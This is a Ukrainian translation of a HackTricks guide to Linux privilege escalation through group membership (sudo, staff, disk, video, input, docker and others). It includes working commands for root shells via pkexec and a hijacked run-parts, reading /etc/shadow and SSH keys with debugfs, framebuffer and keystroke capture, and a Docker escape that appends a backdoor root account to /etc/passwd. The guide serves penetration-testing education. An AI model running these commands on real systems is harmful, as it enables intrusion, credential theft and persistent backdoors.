# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Цікаві групи — підвищення привілеїв у Linux

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Групи sudo/адміністраторів

### <span class="translation-source-anchor" id="pe---method-1"></span>**Підвищення привілеїв — метод 1**

**Іноді** політика системи в **/etc/sudoers** (або включений до неї файл) містить такі записи:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Це означає, що будь-який користувач, який відповідає одному з цих записів, може виконувати будь-яку команду від імені будь-якого цільового користувача через `sudo` (з урахуванням решти політики).<sup>[[3]](#references)</sup>

Якщо це так, **щоб стати root, достатньо виконати**:

```
sudo su
```

Якщо `sudo -l` дозволяє обмежений виклик `adduser` лише з іменем користувача, перевірте, чи створює команда однойменну основну групу, якої ще немає. Новий обліковий запис у цій групі може отримати привілеї, якщо чинна політика sudoers уже надає їх групі `%group`; перш ніж вважати це шляхом підвищення привілеїв, перевірте і поведінку створення групи, і правило для групи. Створення облікового запису змінює систему, тому спершу перевірте політику.

### <span class="translation-source-anchor" id="pe---method-2"></span>Підвищення привілеїв — метод 2

Знайдіть усі бінарні файли з SUID і перевірте, чи є серед них **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Якщо **pkexec є бінарним файлом із SUID**, він може виконати програму від імені іншого користувача лише за умови, що polkit дозволяє запитану дію; сам біт SUID не гарантує отримання root. Перевірте встановлену політику та авторизацію цільового сеансу, а не припускайте, що членства в групах **sudo** або **admin** достатньо.<sup>[[4]](#references)[[5]](#references)</sup>

Для окремого шляху [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt) спершу перевірте, що `pkexec` — це виконуваний файл із власником **root і встановленим SUID** . Встановлений бінарний файл без цього біта не є локальним способом підвищення привілеїв через SUID, описаним у рекомендації з безпеки. Номер версії з upstream — лише підказка: дистрибутиви можуть [переносити виправлення в старіші версії пакетів](https://ubuntu.com/security/CVE-2021-4034), тому перш ніж вважати пакет вразливим, перевірте пакет постачальника та засоби пом’якшення ризику.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) — це інший шлях через polkit: гонка авторизації D-Bus, а не вразливість SUID у `pkexec`. Перевірте встановлений пакет polkit від постачальника та з’ясуйте, чи може доступна привілейована дія D-Bus призвести до корисної зміни; для створення облікового запису також потрібна відповідна служба, наприклад AccountsService, а доступ нової групи до sudo залежить від чинної політики sudo. Зазначена версія polkit або сама наявність встановленої служби — лише підстава для подальшої перевірки, особливо з огляду на те, що постачальники можуть [переносити виправлення](https://access.redhat.com/security/cve/cve-2021-3560). Пасивне збирання інформації не має запускати цю гонку.

У дистрибутивах, де досі використовується старіший бекенд Local Authority, перевірте його правила для груп за допомогою:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Відповідні назви груп і типові налаштування різняться залежно від дистрибутива; група тут має значення лише тоді, коли її вказано в локальній політиці.<sup>[[5]](#references)</sup>

**Щоб стати root, можна виконати**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Якщо спробувати виконати **pkexec** і отримати таку **помилку**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

У сеансі SSH без зареєстрованого агента автентифікації `pkexec` може завершитися цією помилкою, навіть якщо політика дозволяє дію; у документації polkit `pkttyagent` описано як текстовий агент автентифікації для сеансів без графічного середовища. Точна поведінка залежить від версії та дистрибутива, тому перевірте локальну політику й налаштування агента. Для деяких версій NixOS повідомляли про обхідний спосіб із використанням **2 різних SSH-сеансів**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

ACL, що забороняє одному обліковому запису доступ до `su`, поширюється на цей виконуваний файл, а не на всі способи виконання дії, дозволеної адміністратором. Якщо облікові дані адміністратора було отримано окремо, перевірте, чи дозволяє чинна політика polkit окрему дію, наприклад запуск тимчасової системної служби через `systemd-run`, яку особу приймає агент автентифікації та від імені якої особи працюватиме створена служба. [Polkit розрізняє автентифікацію як власника сеансу та як адміністратора](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), а [systemd-run може запросити тимчасову службу в системного менеджера](https://systemd.io/CONTROL_GROUP_INTERFACE/). Запис в історії, встановлена команда чи доступний для читання файл політики самі по собі не підтверджують наявність дозволу або дійсність облікових даних; під час пасивної перевірки не слід вводити облікові дані чи запускати службу.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Група wheel

Іноді політика sudoers може також містити такий запис:

```
%wheel	ALL=(ALL:ALL) ALL
```

Це означає, що будь-який користувач, на якого поширюється цей запис, може виконувати будь-яку команду від імені будь-якого цільового користувача через `sudo` (з урахуванням решти політики).<sup>[[3]](#references)</sup>

Якщо це так, щоб **стати root, достатньо виконати**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Група shadow

У системах, де це дозволено правами доступу, користувачі групи **shadow** можуть **читати** **/etc/shadow**; перевірте фактичні права доступу та ACL на цільовій системі:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Отже, прочитайте файл і спробуйте **зламати кілька хешів**.

Коротко про нюанси стану блокування під час аналізу хешів:
- Записи з `!` або `*` зазвичай не придатні для інтерактивного входу за паролем.
- `!hash` означає, що пароль заблоковано; решта символів — це поле пароля до його блокування.
- Поле зі значенням `*` не є дійсним хешем `crypt(3)` і унеможливлює вхід у UNIX за паролем; не робіть із цього висновок про те, чи було раніше встановлено пароль.
Це корисно для класифікації облікових записів, навіть якщо прямий вхід заблоковано.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Група staff

**staff**: дає користувачам змогу додавати локальні зміни до системи (`/usr/local`) без прав root (зауважте, що виконувані файли в `/usr/local/bin` є у змінній PATH кожного користувача й можуть «перекривати» однойменні виконувані файли в `/bin` і `/usr/bin`). Порівняйте з групою «adm», яка більше пов’язана з моніторингом і безпекою.<sup>[[2]](#references)[[7]](#references)</sup>

У конфігураціях Debian, де `/usr/local/bin` стоїть перед `/usr/bin` у `PATH` (як у прикладах нижче), команда без зазначення повного шляху спершу знаходиться в `/usr/local/bin`; перевірте фактичне значення `PATH` у цільовій системі.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Якщо привілейований процес шукає команду без зазначення повного шляху в доступному для запису каталозі `/usr/local/bin`, підміна цієї команди може призвести до її виконання з привілеями процесу; перед тестуванням перевірте фактичний шлях і спосіб запуску.

У системах Ubuntu `pam_motd` запускає виконувані скрипти через `run-parts --lsbsysinit` від імені root під час входу; завдання cron також можуть використовувати `run-parts`, але це залежить від дистрибутива та конфігурації.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Під час нового входу через SSH `pspy` може допомогти підтвердити, чи справді цей шлях виконується на цільовій системі; він може спостерігати за командними рядками процесів без прав root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Експлойт**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Група disk

Членство в групі **disk** може надавати прямий доступ до блокових пристроїв і часто є **майже рівнозначним доступу root**; Debian описує його як здебільшого еквівалентний root, але перевірте фактичні дозволи пристроїв і конфігурацію сховища на цільовій системі.<sup>[[7]](#references)</sup>

Серед типових шляхів до пристроїв є `/dev/sd*`, але в NVMe та інших конфігураціях сховища використовуються інші назви.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` працює з файловими системами ext2/ext3/ext4; такі шляхи, як `/root` і `/etc/shadow`, наведені вище, позначають файли у відкритій файловій системі, тоді як другий аргумент `dump` — це шлях виведення у файловій системі хоста.<sup>[[8]](#references)</sup> Наприклад, ця команда витягує `/tmp/asd1.txt` з відкритої файлової системи до `/tmp/asd2.txt` у файловій системі хоста:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Параметр `-w` відкриває файлову систему для читання й запису, а команда `write` копіює файл хоста у відкриту файлову систему. Не використовуйте її на змонтованій активній файловій системі, оскільки прямі зміни можуть її пошкодити; за можливості працюйте з офлайн-образом.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Група video

За допомогою команди `w` можна дізнатися, **хто ввійшов у систему** ; вона виведе результат приблизно такого вигляду.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Запис **tty1** позначає першу віртуальну консоль Linux; сам по собі він не доводить, що користувач фізично перебуває за комп’ютером, особливо в контейнерах та інших середовищах.<sup>[[21]](#references)</sup>

У системах, де доступний для читання пристрій framebuffer, членство в групі **video** може надавати доступ до цього пристрою. В інтерфейсі framebuffer Linux `/dev/fb0` описано як доступний для читання пристрій пам’яті, який можна скопіювати, щоб отримати знімок екрана; шлях `/sys/class/graphics/fb0/virtual_size` доступний лише за наявності відповідного атрибута fbdev у sysfs, тож спершу перевірте цільову систему.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Якщо встановлена версія **GIMP** підтримує імпортування необроблених даних, відкрийте **`screen.raw`** за допомогою цього імпортера; підтримка й елементи керування відрізняються залежно від версії та плагіна.<sup>[[22]](#references)</sup>

![Група disk — група video: щоб відкрити необроблене зображення, можна скористатися GIMP: виберіть файл screen.raw і тип файлу Raw image data](<../../../images/image (463).png>)

Установіть ширину й висоту зображення відповідно до геометрії framebuffer; спробуйте доступні формати пікселів і типи зображень, доки результат не стане розбірливим.<sup>[[9]](#references)</sup>

![Група disk — група video: змініть ширину й висоту відповідно до параметрів екрана та перевірте різні типи зображень (виберіть той, на якому екран видно найкраще)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Група input

У системах, де група `input` має права читання пристроїв клавіатурних подій, її учасник може спостерігати за необробленими натисканнями клавіш із такого пристрою. Спершу перевірте фактичний режим доступу й ACL: активне локальне сеансове середовище може надавати доступ через ACL `uaccess`, а сама назва групи не гарантує доступу.<sup>[[23]](#references)[[24]](#references)</sup>

Знайдіть обробник клавіатури `eventX`, переконайтеся, що поточний обліковий запис має право читати його вузол, а потім відстежте короткий авторизований тест за допомогою `evtest`. **Не** використовуйте `--grab`: цей параметр отримує монопольний доступ і може завадити іншим програмам отримувати введення.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` повідомляє коди клавіш, а не готовий текст: значення `1` означає натискання, `0` — відпускання, а `2` — повторення. Це може розкрити клавіші, набрані в іншому сеансі за допомогою тієї самої фізичної клавіатури, зокрема облікові дані, але саме по собі не надає доступу root. Композитор робочого столу не скасовує доступу до вузла сирого пристрою.<sup>[[25]](#references)</sup>

Докладніше про перевірки ідентичності та сеансу див. у розділі [користувачі та сеанси](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Група root

Членство в групі **root** не надає UID root, але файли, що належать `root` і доступні групі для запису, усе ще можуть становити інтерес, якщо їх використовують привілейовані служби або бібліотеки. Перш ніж вважати такий файл шляхом до підвищення привілеїв, перевірте його фактичні дозволи та спосіб використання.

**Перевірте, які файли можуть змінювати учасники групи root**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Група Docker

У стандартних інсталяціях Docker із привілеями root членство в групі `docker` надає доступ рівня root до демона Docker. Оскільки монтування прив’язкою за замовчуванням доступні для запису, користувач, який може керувати цим демоном, здатен змонтувати кореневий каталог хоста `/` у контейнер і змінювати файли хоста; фактично це надає права root на хості.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Членство в групах може бути неузгодженим між `/etc/group`, `/etc/gshadow` і токеном поточного процесу. Якщо користувача немає у виводі `id -nG`, але команда `newgrp docker` виконується успішно, перевірте групу, яку показує команда `id` у новій оболонці, а також чи справді сокет Docker доступний для запису й обслуговується демоном із привілеями root. Самої назви групи недостатньо, щоб підтвердити контроль над хостом. Обмежте час автоматичної перевірки `newgrp`, щоб запит пароля не призупинив збір даних.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Нарешті, якщо вам не подобається жодна з наведених вище пропозицій або вони з якоїсь причини не працюють (фаєрвол API Docker?), завжди можна спробувати **запустити привілейований контейнер і втекти з нього** , як пояснено тут:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Якщо у вас є дозволи на запис до сокета Docker, прочитайте [**цю публікацію про підвищення привілеїв через зловживання сокетом Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Група lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Група adm

Зазвичай **члени** групи **`adm`** мають дозвіл **читати файли журналів** , розташовані в _/var/log/_.\
Тому, якщо ви скомпрометували обліковий запис користувача з цієї групи, обов’язково **перегляньте журнали**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Групи backup / operator / lp / mail

Значення цих груп залежать від служб і дистрибутива. У документації Debian для `backup` зазначено делеговане резервне копіювання та відновлення, для `lp` — служби друку, а для `mail` — `/var/mail`; тому перш ніж вважати членство шляхом до підвищення привілеїв, перевірте локальні дозволи.<sup>[[7]](#references)</sup>

Частіше вони є векторами **пошуку облікових даних** , а не безпосереднього отримання прав root:
- **backup**: можуть відкривати доступ до архівів із конфігураціями, ключами, дампами баз даних або токенами.
- **operator**: операційний доступ, специфічний для платформи, який може розкрити чутливі дані під час виконання.
- **lp**: черги друку та спул-файли можуть містити вміст документів.
- **mail**: поштові спули можуть розкривати посилання для скидання пароля, одноразові паролі та внутрішні облікові дані.

Розглядайте членство в цій групі як знахідку високого рівня ризику щодо розкриття даних і перевірте повторне використання паролів/токенів.

## <span class="translation-source-anchor" id="auth-group"></span>Група auth

В OpenBSD, коли налаштовано S/Key, `/etc/skey` належить `root:auth`, а доступ до її записів вимагає членства в групі `auth`; Записи YubiKey зберігаються в `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Вразлива конфігурація OpenBSD 6.6 із увімкненими S/Key або YubiKey дозволяла локальним користувачам із привілеями групи `auth` отримати права root; Qualys описує необхідні передумови й ланцюжок експлуатації, а PoC за посиланням реалізує цей сценарій.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Автентифікація pkexec/pkttyagent без графічного сеансу (проблема NixOS № 18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups — вікі Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — сторінки посібника Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — довідковий посібник polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — довідковий посібник polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — сторінка посібника Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Посібник із безпеки Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — сторінка посібника Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Пристрій кадрового буфера — документація ядра Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — сторінки посібника Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — сторінки посібника Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — неповноважне спостереження за процесами Linux](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Керування Docker без прав root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Запуск контейнерів — документація Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — сторінки посібника OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — сторінки посібника OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Уразливості автентифікації в OpenBSD — рекомендація з безпеки Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC локальної експлуатації](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — сторінка посібника Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Виділені пристрої Linux (версія 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Імпорт і експорт зображень — документація GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Рекомендації щодо дозволів для пристрою beep — вихідний код Debian](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — посібник systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Коди подій введення — документація ядра Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — сторінки посібника Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
